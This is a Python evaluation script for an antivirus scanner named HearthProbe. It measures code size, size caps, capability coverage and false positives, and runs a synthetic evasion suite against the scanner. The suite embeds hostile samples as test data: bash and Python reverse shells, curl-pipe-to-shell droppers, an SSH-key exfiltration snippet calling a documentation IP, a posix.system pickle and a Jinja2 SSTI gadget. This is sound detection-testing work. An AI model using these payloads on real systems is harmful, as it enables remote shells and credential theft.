#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Experiment 1: HearthProbe Capability Gap & Baseline Adversarial Audit.

Measures:
  1. Exact live codebase LOC & file inventory across HearthProbe and unintegrated
     cross-engine HearthAV assets (HearthProc, HearthMem, HearthMesh, HearthShell,
     HearthProvenance, HearthKernelForensics, HearthImmune).
  2. Exact hard size/window caps extracted directly from live source files.
  3. 16-dimension Deep File Inspection capability matrix for current HearthProbe.
  4. Real host file baseline (n=60 stratified OS files, including known edge cases).
  5. 10-probe benign synthetic adversarial deep-evasion suite (E01-E10, zero
     real malware, zero execution, zero EICAR written to disk).

Evaluates pre-registered hypotheses H1 & H2.
"""

from __future__ import annotations

import hashlib
import json
import os
import random
import re
import statistics
import struct
import sys
import tempfile
import time
import zlib
from collections import Counter
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[4]
for _sub in (
    "scanning",
    "monitoring",
    "hearthshell",
    "audit_policy",
    "immune",
    "offline_rescue",
    "unified_core",
):
    _p = str(REPO_ROOT / "HearthAV" / "src" / _sub)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe  # noqa: E402
import hearthprobe_binary_cpu as hp_cpu  # noqa: E402
import hearthprobe_ml  # noqa: E402
import hearthshell_python_ast as hs_py  # noqa: E402
import scanner  # noqa: E402

OUT_PATH = Path(__file__).resolve().parents[1] / "reports" / "exp1_results.json"


def _count_loc(paths: list[Path]) -> tuple[int, int]:
    total = 0
    count = 0
    for p in paths:
        if p.is_file():
            count += 1
            try:
                total += sum(1 for _ in p.open("r", encoding="utf-8", errors="ignore"))
            except OSError:
                pass
    return count, total


def _inventory_codebase() -> dict[str, Any]:
    src = REPO_ROOT / "HearthAV" / "src"
    core = REPO_ROOT / "HearthAV" / "core"

    groups: dict[str, list[Path]] = {
        "hearthprobe_py": sorted((src / "scanning").glob("hearthprobe*.py")),
        "scanner_py": [src / "scanning" / "scanner.py", src / "scanning" / "inspection.py",
                       src / "scanning" / "scan_files.py", src / "scanning" / "scan_preflight.py"],
        "hearthprobe_rs": sorted((core / "crates" / "hearth-probe" / "src").rglob("*.rs")),
        "scan_worker_rs": sorted((core / "bins" / "hearth-scan-worker" / "src").rglob("*.rs")),
        "hearthproc_py": sorted((src / "monitoring").glob("proc_inspect*.py")),
        "hearthmem_py": sorted((src / "monitoring").glob("mem_inspector*.py")),
        "hearthmesh_py": sorted((src / "monitoring").glob("hearth_mesh*.py")),
        "hearthmesh_rs": sorted((core / "crates" / "hearth-fusion" / "src" / "mesh").rglob("*.rs")),
        "hearthshell_specialists_py": [
            src / "hearthshell" / name for name in (
                "hearthshell_binary_explain.py",
                "hearthshell_python_ast.py",
                "hearthshell_powershell.py",
                "hearthshell_pdg.py",
                "hearthshell_dsl.py",
                "hearthshell_detonate.py",
                "hearthshell_nlg.py",
                "hearthshell_actionable.py",
            )
        ],
        "hearth_provenance_rs": sorted((core / "crates" / "hearth-provenance" / "src").rglob("*.rs")),
        "hearth_kernel_forensics_rs": sorted((core / "crates" / "hearth-kernel-forensics" / "src").rglob("*.rs")),
        "hearth_immune_ml_py": [src / "immune" / "hearth_immune_ml.py"],
    }

    inv: dict[str, Any] = {}
    for name, files in groups.items():
        n_files, loc = _count_loc(files)
        inv[name] = {"files": n_files, "loc": loc}

    hp_total_loc = inv["hearthprobe_py"]["loc"] + inv["hearthprobe_rs"]["loc"] + inv["scan_worker_rs"]["loc"]
    asset_keys = (
        "hearthproc_py", "hearthmem_py", "hearthmesh_py", "hearthmesh_rs",
        "hearthshell_specialists_py", "hearth_provenance_rs",
        "hearth_kernel_forensics_rs", "hearth_immune_ml_py",
    )
    assets_total_loc = sum(inv[k]["loc"] for k in asset_keys)
    inv["summary"] = {
        "hearthprobe_total_loc": hp_total_loc,
        "cross_engine_assets_total_loc": assets_total_loc,
        "asset_to_probe_ratio": round(assets_total_loc / max(1, hp_total_loc), 3),
    }
    return inv


def _extract_size_caps() -> dict[str, Any]:
    worker_rs = (REPO_ROOT / "HearthAV" / "core" / "bins" / "hearth-scan-worker" / "src" / "main.rs").read_text(
        encoding="utf-8", errors="ignore"
    )
    worker_caps: dict[str, str] = {}
    for key in ("MAX", "OVERSIZED_WINDOW", "STREAM_SCAN_MAX", "MIDDLE_CHUNK", "ELF_SEG_WINDOW", "MAX_ELF_EXEC_SCAN_BYTES"):
        m = re.search(rf"const\s+{key}\s*:\s*[^=]+=\s*([^;]+);", worker_rs)
        if m:
            worker_caps[key] = m.group(1).strip()

    return {
        "hearthprobe_py": {
            "MAX_READ_BYTES": hearthprobe.MAX_READ_BYTES,
            "MAX_EXTRACTED_VIEWS_ANALYZED": hearthprobe.MAX_EXTRACTED_VIEWS_ANALYZED,
            "MAX_STAGE1_BUDGET_BYTES": hearthprobe.MAX_STAGE1_BUDGET_BYTES,
            "MAX_STAGE3_VIEWS": hearthprobe.MAX_STAGE3_VIEWS,
            "MAX_RECOVERED_VIEWS_PER_BIN": hearthprobe.MAX_RECOVERED_VIEWS_PER_BIN,
            "MAX_RECOVERED_VIEW_BYTES": hearthprobe.MAX_RECOVERED_VIEW_BYTES,
        },
        "hearthprobe_ml_py": {
            "MAX_STAT_SCAN_BYTES": hearthprobe_ml.MAX_STAT_SCAN_BYTES,
        },
        "scanner_py": {
            "SAMPLE": scanner.SAMPLE,
            "TEXT_BUDGET": scanner.TEXT_BUDGET,
            "ARCHIVE_BUDGET": scanner.ARCHIVE_BUDGET,
            "BINARY_BUDGET": scanner.BINARY_BUDGET,
        },
        "hearth_scan_worker_rs": worker_caps,
    }


def _capability_matrix() -> dict[str, Any]:
    # 1.0 = implemented, 0.5 = partial, 0.0 = missing in current HearthProbe standalone
    dims = [
        ("D01_MultiStage_Polyglot_Container", 1.0, "Stage 0 carving, ZIP/TAR/AR/CPIO/GZ/BZ2/XZ/ZSTD, PNG/JPEG/GIF/PDF polyglots"),
        ("D02_Deobfuscation_XOR_Cribs", 0.5, "Multi-codec & cribbed XOR in Stage 1/3; lacks blind spectral repeating-key XOR recovery"),
        ("D03_Size_Invariant_Streaming", 0.0, "Hard capped at 32 MiB (Py) / 64 MiB (Rust worker); Stage 4B capped at 128 KiB head+tail"),
        ("D04_Exact_ChangePoint_Localization", 0.0, "Fixed stride 4 KiB entropy scan capped at 128 KiB; no PELT/CUSUM full-file segmentation"),
        ("D05_HigherOrder_InfoTheory", 0.0, "0th-order Shannon H1 + chi2 only; no Renyi spectrum, bigram MI, NCD, or byte-stuffing sub-streams"),
        ("D06_LowEntropy_Packing_Defense", 0.0, "h_thresh=7.65 misses Mantovani (NDSS 2020) low-entropy byte-stuffed/nibble-packed blobs"),
        ("D07_Statistical_File_Nature", 0.0, "Relies on magic headers + extensions; no Jensen-Shannon/Markov headerless Chameleon fallback"),
        ("D08_AI_ML_Artifact_Inspection", 0.0, "No Pickle opcode VM audit, Safetensors offset validation, or GGUF Jinja2 SSTI scanner"),
        ("D09_Deep_Language_Specialists", 0.5, "Stage 2 ACG + Stage 3 ELF/bytecode; does not fuse HearthShell Python AST/PS/PDG/Go/Rust SBOM"),
        ("D10_Provenance_Calibration", 0.0, "Standalone HearthProbe has no dpkg/APT/FDO provenance context (produces uncontextualized OS FPs)"),
        ("D11_Live_Process_Linkage", 0.0, "Zero integration with HearthProc /proc inode/pidfd or HearthMem disk-vs-RAM checks"),
        ("D12_Uncertainty_Epistemic_Calculus", 0.0, "Single scalar [0..10] score; no Subjective Logic (b, d, u) vacuity or dissonance separation"),
        ("D13_Monotone_Risk_Guarantee", 0.5, "Deduped max-base fusion helps, but truncation/sampling caps can collapse risk silently to 0.0/T0"),
        ("D14_Mesh_VoI_Deep_Escalation", 0.0, "HearthMesh has CueKind::ProbeScan only; no separate VoI-gated CueKind::DeepProbe tier"),
        ("D15_Plain_English_MultiAxis_Scores", 0.5, "hearthprobe_explain.py maps signals cleanly, but omits file nature, provenance, coverage %, b/d/u, live PID"),
        ("D16_OptIn_MicroVM_Detonation_Hook", 0.0, "hearthshell_detonate.py exists separately; never invoked for extreme-uncertainty binaries"),
    ]
    score = sum(v for _, v, _ in dims)
    return {
        "dimensions": [{"id": d, "score": s, "note": n} for d, s, n in dims],
        "achieved": score,
        "possible": float(len(dims)),
        "coverage_pct": round(100.0 * score / len(dims), 2),
    }


def _make_minimal_elf(extra: bytes = b"") -> bytes:
    """Build a valid minimal synthetic 64-bit ELF header + section/payload bytes."""
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = e_ident + struct.pack(
        "<HHIQQQIHHHHHH",
        2,      # ET_EXEC
        62,     # EM_X86_64
        1,      # EV_CURRENT
        0x401000,
        64,     # e_phoff
        0,      # e_shoff
        0,      # e_flags
        64,     # e_ehsize
        56,     # e_phentsize
        1,      # e_phnum
        64,     # e_shentsize
        0,      # e_shnum
        0,      # e_shstrndx
    )
    phdr = struct.pack(
        "<IIQQQQQQ",
        1,      # PT_LOAD
        5,      # PF_R | PF_X
        0,
        0x400000,
        0x400000,
        64 + 56 + len(extra),
        64 + 56 + len(extra),
        0x1000,
    )
    return ehdr + phdr + extra


def _shake_bytes(seed: bytes, n: int) -> bytes:
    return hashlib.shake_256(seed).digest(n)


def _byte_stuffed_cipher(seed: bytes, raw_len: int) -> bytes:
    """Mantovani-style low-entropy byte-stuffed random payload (H1 ~ 4.8 bits/byte)."""
    ct = _shake_bytes(seed, raw_len)
    out = bytearray(raw_len * 2)
    out[0::2] = ct
    return bytes(out)


def _make_synthetic_pickle_rce() -> bytes:
    # Benign synthetic protocol 4 pickle: GLOBAL posix.system('echo test.example') REDUCE STOP
    # Constructed purely as raw bytes; NEVER unpickled!
    return b"\x80\x04cposix\nsystem\n\x8c\x11echo test.example\x85R."


def _make_synthetic_gguf_ssti() -> bytes:
    # Benign synthetic GGUF v3 header with Jinja2 SSTI chat_template string
    hdr = b"GGUF" + struct.pack("<IQQ", 3, 0, 1)
    key = b"tokenizer.chat_template"
    val = b"{{ ''.__class__.__mro__[1].__subclasses__() }}"
    return hdr + struct.pack("<Q", len(key)) + key + struct.pack("<IQ", 8, len(val)) + val


def _run_adversarial_suite() -> dict[str, Any]:
    probes: list[dict[str, Any]] = []

    # E01: 40 MiB padded file with synthetic reverse-shell payload at 36 MiB
    revshell = b"\nbash -i >& /dev/tcp/198.51.100.10/4444 0>&1\n"
    with tempfile.NamedTemporaryFile(suffix=".sh", delete=False) as tf:
        e01_path = Path(tf.name)
        chunk = b"# benign padding line for bloated test fixture\n" * 2048
        written = 0
        target = 36 * 1024 * 1024
        while written < target:
            take = min(len(chunk), target - written)
            tf.write(chunk[:take])
            written += take
        tf.write(revshell)
        tf.write(chunk[: 4 * 1024 * 1024 - len(revshell)])
    try:
        r1 = hearthprobe.scan_file(e01_path)
    finally:
        e01_path.unlink(missing_ok=True)
    probes.append({
        "id": "E01_BLOATED_40MIB_SCRIPT",
        "mitre": "T1027.001",
        "detected": bool(r1["detected"]),
        "tier": r1["tier"],
        "score": r1["score"],
        "limits": r1["limits"],
        "note": "40 MiB script with synthetic revshell at 36 MiB (past 32 MiB MAX_READ_BYTES)",
    })

    # E02: 70 MiB overlay with synthetic ELF+payload at 66 MiB
    # Compare against Rust STREAM_SCAN_MAX = 64 MiB as well as Py 32 MiB cap
    with tempfile.NamedTemporaryFile(suffix=".bin", delete=False) as tf:
        e02_path = Path(tf.name)
        tf.write(b"\x00" * (1024 * 1024))
        tf.seek(66 * 1024 * 1024)
        tf.write(_make_minimal_elf(b"curl http://198.51.100.20/p.sh | bash\n/etc/shadow\n"))
        tf.seek(70 * 1024 * 1024 - 1)
        tf.write(b"\x00")
    try:
        r2 = hearthprobe.scan_file(e02_path)
    finally:
        e02_path.unlink(missing_ok=True)
    probes.append({
        "id": "E02_BLOATED_70MIB_OVERLAY",
        "mitre": "T1027.001",
        "detected": bool(r2["detected"]),
        "tier": r2["tier"],
        "score": r2["score"],
        "limits": r2["limits"],
        "note": "70 MiB sparse/overlay with synthetic ELF at 66 MiB (past Py 32 MiB & Rust 64 MiB caps)",
    })

    # E03: Low-entropy byte-stuffed random payload inside synthetic ELF
    stuffed = _byte_stuffed_cipher(b"mantovani-ndss-2020", 16384)
    e03_elf = _make_minimal_elf(stuffed)
    r3 = hearthprobe.scan_bytes("low_ent.elf", e03_elf)
    h3, chi3 = hp_cpu._entropy_and_chi2(stuffed)
    packed_hits = hp_cpu._find_localized_packed_4k_blocks(stuffed)
    probes.append({
        "id": "E03_LOW_ENTROPY_PACKED",
        "mitre": "T1027",
        "detected": bool(r3["detected"]),
        "tier": r3["tier"],
        "score": r3["score"],
        "h1_shannon": round(h3, 4),
        "chi2": round(chi3, 2),
        "packed_4k_hits": len(packed_hits),
        "note": "Mantovani-style 0x00-interleaved ciphertext (H1~4.9 < 7.65 threshold)",
    })

    # E04: Repeating 19-byte non-cribbed XOR key encrypting benign synthetic threat script
    pt = (
        b"import os, socket, subprocess\n"
        b"s = socket.socket(); s.connect(('198.51.100.30', 4444))\n"
        b"for fd in (0, 1, 2): os.dup2(s.fileno(), fd)\n"
        b"subprocess.call(['/bin/sh', '-i'])\n"
    ) * 40
    key19 = bytes([0xA7, 0x3C, 0x91, 0x5E, 0xD2, 0x18, 0x6F, 0xC4, 0x2B, 0x83,
                   0x59, 0xE6, 0x41, 0x9A, 0x0D, 0x74, 0xB8, 0x62, 0x37])
    ct19 = bytes(b ^ key19[i % len(key19)] for i, b in enumerate(pt))
    r4 = hearthprobe.scan_bytes("xor19.bin", ct19)
    probes.append({
        "id": "E04_REPEATING_KEY_XOR_19B",
        "mitre": "T1027",
        "detected": bool(r4["detected"]),
        "tier": r4["tier"],
        "score": r4["score"],
        "note": "Synthetic script XOR-encrypted with unseen 19-byte repeating key (no crib)",
    })

    # E05: Python LOTL socket + dup2 + subprocess (compare HearthProbe vs HearthShell AST)
    py_lotl = (
        "import os, socket, subprocess\n"
        "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
        "s.connect(('198.51.100.10', 4444))\n"
        "os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)\n"
        "subprocess.call(['/bin/sh', '-i'])\n"
    )
    r5 = hearthprobe.scan_bytes("lotl.py", py_lotl.encode("utf-8"))
    r5_ast = hs_py.analyze_python_code(py_lotl)
    probes.append({
        "id": "E05_PYTHON_LOTL_SOCKET_DUP2",
        "mitre": "T1059.006",
        "detected": bool(r5["detected"]),
        "tier": r5["tier"],
        "score": r5["score"],
        "hearthshell_ast_threat_count": len(r5_ast.get("threats", []) or r5_ast.get("findings", [])),
        "hearthshell_ast_risk": r5_ast.get("risk_tier") or r5_ast.get("tier") or str(r5_ast.get("risk", "")),
        "hearthshell_ast_hit": bool(
            r5_ast.get("findings") or r5_ast.get("threats") or r5_ast.get("detected")
        ),
        "note": "Compare standalone HearthProbe vs HearthShell Python AST specialist",
    })

    # E06: Pickle ML model RCE opcodes (bytes only, never unpickled)
    pkl_bytes = _make_synthetic_pickle_rce()
    r6 = hearthprobe.scan_bytes("model.pkl", pkl_bytes)
    probes.append({
        "id": "E06_PICKLE_ML_RCE_OPCODES",
        "mitre": "T1059+T1204",
        "detected": bool(r6["detected"]),
        "tier": r6["tier"],
        "score": r6["score"],
        "note": "Raw pickle protocol 4 opcodes calling posix.system (never executed)",
    })

    # E07: GGUF v3 header + Jinja2 SSTI chat template
    gguf_bytes = _make_synthetic_gguf_ssti()
    r7 = hearthprobe.scan_bytes("weights.gguf", gguf_bytes)
    probes.append({
        "id": "E07_GGUF_JINJA_SSTI",
        "mitre": "T1195.002",
        "detected": bool(r7["detected"]),
        "tier": r7["tier"],
        "score": r7["score"],
        "note": "Synthetic GGUF v3 tokenizer.chat_template Jinja2 SSTI gadget",
    })

    # E08: Headerless chameleon script (.png extension + 128B junk header)
    cham = b"JUNK_NON_PNG_HDR" * 8 + b"\ncurl -s http://203.0.113.5/stage2.sh | sh\n"
    r8 = hearthprobe.scan_bytes("photo.png", cham)
    probes.append({
        "id": "E08_HEADERLESS_CHAMELEON_SCRIPT",
        "mitre": "T1036.007",
        "detected": bool(r8["detected"]),
        "tier": r8["tier"],
        "score": r8["score"],
        "note": "Wrong .png extension + 128 B non-PNG header junk prepended before shell dropper",
    })

    # E09: 6 MiB script with exfil payload at exact midpoint (3 MiB, past Stage 4B 128 KiB head+tail)
    obf_mid = (
        b"\n# mid payload\n"
        b"import pathlib, urllib.request\n"
        b"k = pathlib.Path.home().joinpath('.ssh/id_rsa').read_bytes()\n"
        b"urllib.request.urlopen('http://192.0.2.55/u', data=k)\n"
    )
    pad3m = b"# benign comment line for config script fixture\n" * ((3 * 1024 * 1024) // 48)
    e09_data = pad3m + obf_mid + pad3m
    r9_full = hearthprobe.scan_bytes("big_script.py", e09_data)
    r9_ml = hearthprobe_ml.score_unknown_script_obfuscation(Path("big_script.py"), e09_data)
    probes.append({
        "id": "E09_LARGE_SCRIPT_MIDDLE_PAYLOAD",
        "mitre": "T1027+T1552",
        "detected": bool(r9_full["detected"]),
        "tier": r9_full["tier"],
        "score": r9_full["score"],
        "stage4b_ml_score": r9_ml["anomaly_score"],
        "note": "6 MiB script with cred-exfil at midpoint (3 MiB, outside Stage 4B 128 KiB head+tail)",
    })

    # E10: Diagnostic — headerless raw deflate compressed benign text vs CSPRNG block
    benign_text = (
        "HearthAV benign system documentation paragraph explaining safe local auditing. "
        "Every file scan runs strictly offline without uploading private user documents. "
    ).encode("utf-8") * 1200
    raw_deflate = zlib.compressobj(level=9, wbits=-15).compress(benign_text)
    raw_deflate += zlib.compressobj(level=9, wbits=-15).flush()
    raw_deflate = raw_deflate[:65536] if len(raw_deflate) >= 65536 else (raw_deflate * 16)[:65536]
    # Better: compress semi-varied text so raw deflate is genuinely >= 64 KiB
    varied = "\n".join(
        f"record_{i:06d} host=node{i%97}.example msg=status_ok sha={hashlib.sha256(str(i).encode()).hexdigest()[:24]}"
        for i in range(4000)
    ).encode("utf-8")
    comp = zlib.compressobj(level=6, wbits=-15)
    raw_deflate = (comp.compress(varied) + comp.flush())[:65536]
    csprng_64k = _shake_bytes(b"aes-ctr-sim", 65536)
    h_d, chi_d = hp_cpu._entropy_and_chi2(raw_deflate)
    h_e, chi_e = hp_cpu._entropy_and_chi2(csprng_64k)
    hits_d = len(hp_cpu._find_localized_packed_4k_blocks(raw_deflate))
    hits_e = len(hp_cpu._find_localized_packed_4k_blocks(csprng_64k))
    e10_info = {
        "id": "E10_COMPRESSED_VS_ENCRYPTED_AMBIGUITY",
        "deflate_len": len(raw_deflate),
        "deflate_h1": round(h_d, 4),
        "deflate_chi2": round(chi_d, 2),
        "deflate_packed_4k_hits": hits_d,
        "csprng_h1": round(h_e, 4),
        "csprng_chi2": round(chi_e, 2),
        "csprng_packed_4k_hits": hits_e,
        "confused": hits_d > 0 and hits_e > 0,
        "note": "Headerless raw DEFLATE benign frame vs CSPRNG block under current 4K (H1, chi2) detector",
    }

    evasion_9 = probes  # E01..E09
    det_count = sum(1 for p in evasion_9 if p["detected"])
    return {
        "probes_e01_e09": evasion_9,
        "diagnostic_e10": e10_info,
        "detected_count": det_count,
        "total_evasion_probes": len(evasion_9),
        "recall_pct": round(100.0 * det_count / len(evasion_9), 2),
    }


def _run_host_baseline(n: int = 60) -> dict[str, Any]:
    rng = random.Random(20261227)
    candidates: list[Path] = []
    for d in (Path("/usr/bin"), Path("/usr/sbin"), Path("/etc")):
        if not d.is_dir():
            continue
        try:
            for entry in os.scandir(d):
                if not entry.is_file(follow_symlinks=False):
                    continue
                p = Path(entry.path)
                try:
                    st = p.stat()
                    if 64 <= st.st_size <= 24 * 1024 * 1024 and os.access(p, os.R_OK):
                        candidates.append(p)
                except OSError:
                    pass
        except OSError:
            pass
    candidates.sort()

    selected: list[Path] = []
    for special in (Path("/usr/bin/pop-system-updater"), Path("/usr/bin/gnome-shell-perf-tool")):
        if special.exists() and os.access(special, os.R_OK):
            selected.append(special)
    pool = [p for p in candidates if p not in selected]
    rng.shuffle(pool)
    selected.extend(pool[: max(0, n - len(selected))])

    latencies_ms: list[float] = []
    tiers: Counter[str] = Counter()
    t3_t4_fps: list[dict[str, Any]] = []
    has_nature_or_provenance = 0
    total_bytes = 0

    for p in selected:
        try:
            sz = p.stat().st_size
        except OSError:
            continue
        t0 = time.perf_counter()
        res = hearthprobe.scan_file(p)
        dt = (time.perf_counter() - t0) * 1000.0
        latencies_ms.append(dt)
        total_bytes += sz
        tiers[res["tier"]] += 1
        exp = res.get("explanation", {})
        if exp.get("file_nature") or exp.get("package_provenance"):
            has_nature_or_provenance += 1
        if res["tier"] in ("T3", "T4"):
            t3_t4_fps.append({
                "path": str(p),
                "size": sz,
                "tier": res["tier"],
                "score": res["score"],
                "top_codes": [s["code"] for s in res.get("signals", [])[:3]],
            })

    latencies_ms.sort()
    def pct(vals: list[float], q: float) -> float:
        if not vals:
            return 0.0
        idx = min(len(vals) - 1, int(round(q * (len(vals) - 1))))
        return round(vals[idx], 3)

    return {
        "files_scanned": len(latencies_ms),
        "total_bytes": total_bytes,
        "latency_ms": {
            "mean": round(statistics.mean(latencies_ms), 3) if latencies_ms else 0.0,
            "p50": pct(latencies_ms, 0.50),
            "p95": pct(latencies_ms, 0.95),
            "max": round(max(latencies_ms), 3) if latencies_ms else 0.0,
        },
        "tier_distribution": dict(sorted(tiers.items())),
        "t3_t4_fp_count": len(t3_t4_fps),
        "t3_t4_fp_rate_pct": round(100.0 * len(t3_t4_fps) / max(1, len(latencies_ms)), 2),
        "t3_t4_fp_items": t3_t4_fps,
        "has_nature_or_provenance_count": has_nature_or_provenance,
    }


def main() -> int:
    t_start = time.perf_counter()
    inv = _inventory_codebase()
    caps = _extract_size_caps()
    matrix = _capability_matrix()
    host = _run_host_baseline(60)
    adv = _run_adversarial_suite()

    h1_pass = adv["recall_pct"] >= 80.0
    h2_pass = matrix["coverage_pct"] >= 80.0 and host["t3_t4_fp_count"] == 0

    report = {
        "experiment": "exp1_capability_gap_and_baseline_audit",
        "elapsed_s": round(time.perf_counter() - t_start, 3),
        "codebase_inventory": inv,
        "size_caps": caps,
        "capability_matrix": matrix,
        "host_baseline_60": host,
        "adversarial_suite": adv,
        "hypotheses": {
            "H1": {
                "statement": "Unmodified HearthProbe detects >= 80% of E01-E09 deep-evasion probes.",
                "gate": "recall_pct >= 80.0",
                "measured": adv["recall_pct"],
                "verdict": "ACCEPTED" if h1_pass else "REJECTED",
            },
            "H2": {
                "statement": "Unmodified HearthProbe covers >= 80% of 16 deep-inspection dimensions with 0% T3/T4 OS FP.",
                "gate": "coverage_pct >= 80.0 AND t3_t4_fp_count == 0",
                "measured": {
                    "coverage_pct": matrix["coverage_pct"],
                    "t3_t4_fp_count": host["t3_t4_fp_count"],
                },
                "verdict": "ACCEPTED" if h2_pass else "REJECTED",
            },
        },
    }

    OUT_PATH.parent.mkdir(parents=True, exist_ok=True)
    OUT_PATH.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    print(f"EXP1 complete in {report['elapsed_s']}s -> {OUT_PATH}")
    print(f"  Inventory: HearthProbe={inv['summary']['hearthprobe_total_loc']} LOC | "
          f"Cross-engine assets={inv['summary']['cross_engine_assets_total_loc']} LOC "
          f"({inv['summary']['asset_to_probe_ratio']}x)")
    print(f"  Capability matrix: {matrix['achieved']}/{matrix['possible']} ({matrix['coverage_pct']}%)")
    print(f"  Host baseline (n={host['files_scanned']}): mean={host['latency_ms']['mean']} ms, "
          f"p95={host['latency_ms']['p95']} ms, T3/T4 FPs={host['t3_t4_fp_count']}")
    print(f"  Adversarial E01-E09 recall: {adv['detected_count']}/{adv['total_evasion_probes']} ({adv['recall_pct']}%)")
    print(f"  E10 compressed vs encrypted confused: {adv['diagnostic_e10']['confused']}")
    print(f"  H1={report['hypotheses']['H1']['verdict']} | H2={report['hypotheses']['H2']['verdict']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
